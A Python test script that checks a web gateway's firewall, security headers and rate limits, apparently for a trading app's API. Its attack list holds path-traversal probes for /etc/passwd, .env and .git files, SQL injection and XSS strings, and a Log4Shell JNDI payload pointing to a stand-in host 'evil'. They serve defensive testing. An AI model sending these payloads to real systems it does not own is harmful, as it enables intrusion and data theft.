#!/usr/bin/env python3
"""Check the edge firewall of a running gateway.

    python infra/firewall_check.py                        # local gateway, 127.0.0.1:8080
    python infra/firewall_check.py http://localhost:8080  # any gateway, e.g. the Docker nginx

Use 127.0.0.1 rather than localhost on Windows: localhost tries IPv6 first and
slows every request, so a flood never reaches the rate limit.

Sends attacks that must be blocked and normal traffic that must get through,
and checks the security headers. Rate-limit tests use made-up client IPs in
X-Forwarded-For (trusted from localhost), so they never rate-limit you.
Exit code 1 if any check fails. Stdlib only.
"""
from __future__ import annotations

import base64
import hashlib
import json
import random
import re
import sys
import urllib.error
from concurrent.futures import ThreadPoolExecutor
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080").rstrip("/")
failures: list[str] = []


def fake_ip() -> str:
    # 203.0.113.0/24 is reserved for documentation: never a real client.
    return f"203.0.113.{random.randint(1, 254)}"


def send(method: str, path: str, *, body: bytes | None = None, headers: dict | None = None):
    req = urllib.request.Request(BASE + path, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        try:
            data = e.read()
        except ConnectionError:  # e.g. 413: the gateway closes without reading the body
            data = b""
        return e.code, dict(e.headers), data


def expect(label: str, got: int, want: set[int] | int, extra: str = "") -> None:
    want = {want} if isinstance(want, int) else want
    ok = got in want
    print(f"  {'ok  ' if ok else 'FAIL'} {got:3}  {label}{('  ' + extra) if extra and not ok else ''}")
    if not ok:
        failures.append(f"{label}: got {got}, want {sorted(want)}")


def section(title: str) -> None:
    print(f"\n{title}")


section("Normal traffic gets through")
status, headers, page = send("GET", "/")
expect("home page", status, 200)
expect("market API (signed out -> 401, not blocked)", send("GET", "/api/v1/market/instruments")[0], 401)
expect("search with an apostrophe", send("GET", "/api/v1/market/instruments?q=O%27Brien%20fund")[0], 401)
expect("legit dotted path /.well-known/", send("GET", "/.well-known/security.txt")[0], {200, 404})
email = f"fwcheck{random.randint(0, 10**9)}@example.com"
reg = json.dumps({"email": email, "password": "CheckPass12345!"}).encode()
expect("register", send("POST", "/api/v1/auth/register", body=reg,
                        headers={"Content-Type": "application/json", "X-Forwarded-For": fake_ip()})[0], 201)
html_body = json.dumps({"email": email, "password": "<script>alert(1)</script>"}).encode()
expect("JSON body with HTML is left to the service", send(
    "POST", "/api/v1/auth/login", body=html_body,
    headers={"Content-Type": "application/json", "X-Forwarded-For": fake_ip()})[0], 401)
expect("admin route from a private network", send("GET", "/api/v1/admin/flags")[0], {401, 403})

section("Security headers")
lower = {k.lower(): v for k, v in headers.items()}
for name in ("content-security-policy", "x-content-type-options", "x-frame-options",
             "referrer-policy", "strict-transport-security", "permissions-policy"):
    expect(f"header {name}", 200 if name in lower else 0, 200)
expect("no 'Server: uvicorn' fingerprint", 0 if "uvicorn" in lower.get("server", "") else 200, 200)
csp = lower.get("content-security-policy", "")
# Browsers turn CRLF into LF before hashing an inline script, so do the same.
for script in re.findall(rb"<script>(.*?)</script>", page.replace(b"\r\n", b"\n"), re.S):
    digest = "sha256-" + base64.b64encode(hashlib.sha256(script).digest()).decode()
    expect("inline theme script is allowed by the CSP hash", 200 if digest in csp else 0, 200,
           f"update the hash to '{digest}' in gateway/nginx.conf and infra/firewall.py")

section("Attacks are blocked (403, or 400 when nginx itself rejects a malformed URL)")
attacks = {
    "path traversal": "/../../etc/passwd",
    "encoded traversal": "/static/%2e%2e/%2e%2e/etc/passwd",
    "double-encoded traversal": "/a/%252e%252e/secret",
    "null byte": "/index.html%00.js",
    "secrets file .env": "/.env",
    "git repo": "/.git/config",
    "WordPress probe": "/wp-login.php",
    "phpMyAdmin probe": "/phpmyadmin/",
    "PHP file": "/shell.php",
    "database dump": "/backup.sql",
    "SQL injection (UNION)": "/api/v1/market/instruments?q=1%20UNION%20SELECT%20password%20FROM%20users",
    "SQL injection (OR 1=1)": "/api/v1/market/instruments?q=%27%20OR%201=1--",
    "SQL injection (time-based)": "/api/v1/market/instruments?q=1%20AND%20SLEEP(5)",
    "XSS in query": "/api/v1/market/instruments?q=%3Cscript%3Ealert(1)%3C/script%3E",
    "XSS event handler": "/search?q=x%22%20onerror=alert(1)",
    "Log4Shell in URL": "/api/v1/market/instruments?q=%24%7Bjndi:ldap://evil/a%7D",
}
for label, path in attacks.items():
    status, _, body = send("GET", path)
    expect(label, status, {400, 403})
    if b'"error"' not in body:
        expect(f"{label}: JSON error body", 0, 200)
expect("scanner user agent (sqlmap)", send("GET", "/", headers={"User-Agent": "sqlmap/1.8"})[0], 403)
expect("Log4Shell in user agent", send("GET", "/", headers={"User-Agent": "${jndi:ldap://evil/a}"})[0], 403)

section("Other limits")
expect("TRACE method (405)", send("TRACE", "/")[0], 405)
expect("2 MB body (413)", send("POST", "/api/v1/auth/login", body=b"x" * (2 * 1024 * 1024),
                               headers={"Content-Type": "application/json"})[0], 413)
outsider = {"X-Forwarded-For": fake_ip()}
expect("admin route from the internet (hidden, 404)", send("GET", "/api/v1/admin/flags", headers=outsider)[0], 404)
expect("internal dispatch route from the internet (404)",
       send("POST", "/api/v1/notifications/dispatch", body=b"{}", headers=outsider)[0], 404)

section("Rate limits (429)")


def burst(label: str, method: str, path: str, count: int, body: bytes | None, first_429_by: int) -> None:
    """Send `count` requests at once from one made-up IP, like a real flood."""
    ip = fake_ip()
    hdrs = {"Content-Type": "application/json", "X-Forwarded-For": ip}
    with ThreadPoolExecutor(max_workers=20) as pool:
        replies = list(pool.map(lambda _: send(method, path, body=body, headers=hdrs), range(count)))
    codes = [r[0] for r in replies]
    passed = sum(c != 429 for c in codes)
    ok = 429 in codes and passed <= first_429_by
    expect(f"{label}: at most {first_429_by} of {count} let through (was {passed})",
           429 if ok else codes[-1], 429)
    limited = next((r for r in replies if r[0] == 429), None)
    if limited is not None:
        _, h, b = limited
        expect(f"{label}: JSON error with Retry-After", 200 if b"RATE_LIMITED" in b and any(
            k.lower() == "retry-after" for k in h) else 0, 200)


bad_login = json.dumps({"email": "nobody@example.com", "password": "WrongPass12345"}).encode()
burst("login guessing", "POST", "/api/v1/auth/login", 15, bad_login, first_429_by=7)
burst("AI chat", "POST", "/api/v1/ai/chat", 10, b'{"message":"hi"}', first_429_by=6)
burst("whole API flood", "GET", "/api/v1/market/instruments", 100, None, first_429_by=60)

print()
if failures:
    print(f"{len(failures)} check(s) FAILED:")
    for f in failures:
        print("  -", f)
    sys.exit(1)
print("All firewall checks passed.")
